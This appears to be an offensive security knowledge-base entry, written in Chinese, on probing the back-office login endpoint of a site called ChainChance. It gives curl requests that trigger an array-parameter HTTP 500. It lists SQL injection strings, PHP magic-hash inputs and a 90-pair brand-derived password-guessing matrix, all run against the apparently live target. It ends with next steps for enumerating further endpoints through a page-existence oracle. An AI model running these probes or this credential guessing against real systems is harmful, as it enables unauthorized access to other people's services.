# ChainChance BO 登录 /services/v1/bo/auth 的数组参数 500（类型混淆面）与全部已证否轴

## 0. 结论

- 该接口在**参数为数组**时稳定抛 HTTP 500 / 50B `{"status":false,"message":"Internal server error"}`（sha256_16=`48a0ae2280132fff`），而标量参数恒回 200 / 54B `{"status":false,"message":"Invalid email or password"}`（sha16=`719dacf0e453a0f8`）。
- 500 与账号是否存在**无关**：不存在的邮箱 + `password[]=a` 仍 500；同一邮箱 + 标量 password 回 200/54B。⇒ 分叉只由「参数是数组」触发。
- 响应体仅一句固定文案，**无堆栈、无路径、无 SQL、无框架版本**；无任何认证态提升（无 `status:true`、无可用会话、BO 数据面仍 `Access denied`）。
- 因此只定级 low：**未处理异常导致的响应分叉（类型混淆面存在）**，不是认证绕过、不是数据泄露。
- 价值主要在负面情报：SQLi / 魔法哈希 / 编码归一化 / 超长 / 内容类型 / 90 组品牌派生口令，全部逐字节回落基线，**这条路走不通**。

## 1. 前置条件

1. 目标公网可达（Cloudflare 前置亦可）。
2. 零 Cookie / 零 CSRF / 零验证码。
3. `Content-Type: application/x-www-form-urlencoded`（handler 只读 POST form body 的标量参数；JSON body 与 GET query 直接落 200/0B 空体，会被误判成"路由不存在"）。
4. 桌面 Chrome UA。
5. 串行 ≥2.2s；单目标做有界验证，不做字典穷举、不并发。

## 2. 关键请求（curl，form 编码）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
T=https://<host>

# ① 阴性对照（必做）：标量参数 → 200 / 54B / sha16=719dacf0e453a0f8
curl -sk -A "$UA" -X POST "$T/services/v1/bo/auth" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "Referer: $T/boffice/auth" \
  --data 'email=zz@zz.com&password=zz' \
  -w '\n[%{http_code} %{size_download}]\n'

# ② 主判据：数组型参数 → 500 / 50B / sha16=48a0ae2280132fff
curl -sk -A "$UA" -X POST "$T/services/v1/bo/auth" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "Referer: $T/boffice/auth" \
  --data 'email[]=x&password=x' \
  -w '\n[%{http_code} %{size_download}]\n'

# ③ 决定性对照：换不存在的邮箱，分叉必须不变（证明与账号存在性无关）
curl -sk -A "$UA" -X POST "$T/services/v1/bo/auth" \
  -H 'Content-Type: application/x-www-form-urlencoded' -H "Referer: $T/boffice/auth" \
  --data 'email=zz_nonexist_9999@zzz-notreal.com&password[]=a' -w '\n[%{http_code} %{size_download}]\n'
curl -sk -A "$UA" -X POST "$T/services/v1/bo/auth" \
  -H 'Content-Type: application/x-www-form-urlencoded' -H "Referer: $T/boffice/auth" \
  --data 'email=zz_nonexist_9999@zzz-notreal.com&password=zz' -w '\n[%{http_code} %{size_download}]\n'
#   期望：前者 500/50B，后者 200/54B ⇒ 定界成立
```

## 3. 判据表

| 入参形态 | 期望 | 含义 |
|---|---|---|
| `email=..&password=zz`（标量） | 200 / 54B / `719dacf0e453a0f8` | 正常校验分支（基线） |
| `email[]=x&password=x` | **500 / 50B / `48a0ae2280132fff`** | 数组型 email 直接进字符串上下文，未捕获异常 |
| `email=..&password[]=a` | 500 / 50B 同 sha | password 侧同样无类型防御 |
| `email[]=a&email[]=b&password=x` | 500 / 50B 同 sha | 多元素数组同样命中 |
| `email[0]=..&password=admin` | 500 / 50B 同 sha | 带索引数组同样命中 |
| `email=..&password[$ne]=1` | 500 / 50B 同 sha | 贵金属式键名同样落到数组分支 |
| 仅 `email=`（无 password） / 空 body | 200 / 0B 空体 | handler 提前返回，别当"路由不存在" |
| JSON body（对象/数组/`{}`） | 200 / 0B 空体 | handler 不解析 JSON |
| `GET ?email=&password=` | 200 / 0B 空体 | handler 只读 POST form body |
| `multipart/form-data` | 200 / 54B | 走标量分支 |

判定成立需同时满足：基线 200/54B 与数组分支 500/50B **两条都在**，且换不存在的邮箱后分叉不变。

## 4. 已证否的轴（本节是最省时间的部分，别重复跑）

全部按"逐字节比对基线 sha16"判定，偏离基线 0 次：

- **SQL 注入（8 发）**：`' OR 1=1-- `、`' OR '1'='1`、`admin'--`、`')#`、`\`、`%00`、`admin%00x` → 全部 200/54B。
- **PHP 魔法哈希（4 发）**：`0e123456789012345678901234567890`、`0e00000000000000000000000000000000`、`240610708`、`QNKCDZO` → 全部 200/54B ⇒ **口令比对不是 `==` 松散比较**。
- **email 语义归一化（5 发）**：尾随空格、全大写、`%00@x.com`、300 字符填充、尾随点 → 全部 200/54B ⇒ 无大小写归一、无 RFC 尾部归一、无 MySQL 截断。
- **超长（1 发）**：password 8188 字节 → 200/54B 同 sha。
- **内容类型**：JSON body / GET query → 200/0B；multipart → 200/54B。
- **品牌派生口令矩阵（90 组，90/90 阴）**：email ∈ {admin,sales,legal,support,info,finance,manager}@{品牌主域} ∪ 反向组合；password 覆盖 `ilbet2024 / Ilbet@2024 / ilbet2027 / Ilbet@2027 / il-bet2026 / Ilbet2026@ / ilbet@2026 / Ilbet2026!! / <Brand>2025 / <Brand>@2025 / <Brand>2024 / <Brand>@2024 / Password@123 / P@ssw0rd2026 / Qwerty@123456 / 123456789 / admin123456 / Administrator@123 / welcome2026 / Welcome@123 / admin1234 / Admin@123 / Password123! / P@ssw0rd!` 等模态。
  → 全部 200/54B，零 302、零会话语义变化。
- **累计 149 发有界验证**（19 + 130），全部偏离基线仅那 9 发数组形态。

## 5. 失败时的常见原因（按概率排序）

1. **只发数组形态就宣布"发现 500"**：没有标量基线就无法证明分叉由参数类型触发，必须做第 ③ 组对照。
2. **拿 JSON body 打**：恒 200/0B 空体，看起来像"接口死掉"，实际是 handler 不解析 JSON。
3. **用 GET query 打**：同样 200/0B，别写成"参数校验缺失"。
4. **把 500 当成 SQL 注入成功的信号**：响应体只有一句固定文案，无堆栈/SQL/路径，不具备注入回显特征；且标量注入串全部回落 200/54B。
5. **把"失败也下发 PHPSESSID"当成登录成功**：该站失败也照常发会话 cookie（Max-Age=2592000, secure, HttpOnly, SameSite=Lax），必须回打页面/数据面验证权限。
6. **走会改写 body 的 mitm 代理**：50B / 54B 的逐字节判据会失效；先跑一次基线确认 `size_download=54`。

## 6. 后续正确顺序

1. 先用同站 `/boffice/<page>` 页面存在性 oracle 摸清模块（302→auth = 存在 / 404·16B File not found = 不存在）。
2. 再对 `/services/v1/bo/*` 做方法矩阵（GET/POST/PUT）与参数探针；注意「页面名」与「API 名」不是 1:1（`/boffice/dashboard` 404 而 `/services/v1/bo/dashboard` 200/42B `Access denied`）。
3. 类型混淆这条线到此为止：没有回显、没有认证态提升，继续投入产出比低。

## 7. 配套条目

- `chainchance-boffice-auth-zero-anti-automation-unlimited-cred`：同端点（kb#27685）的**另一面**——无验证码/无 CSRF/无失败锁定/无限速的在线口令验证面（weak-password 归类）。那条记的是"能打多少发"，本条记的是"数组参数会把后端打崩到 500，以及注入/哈希/口令矩阵全部阴性"。两条互补，判据基线（200/54B / sha16=719dacf0e453a0f8）一致。
- `chainchance-boffice-page-existence-oracle-302-404`：页面/端点枚举与两套 404 语义。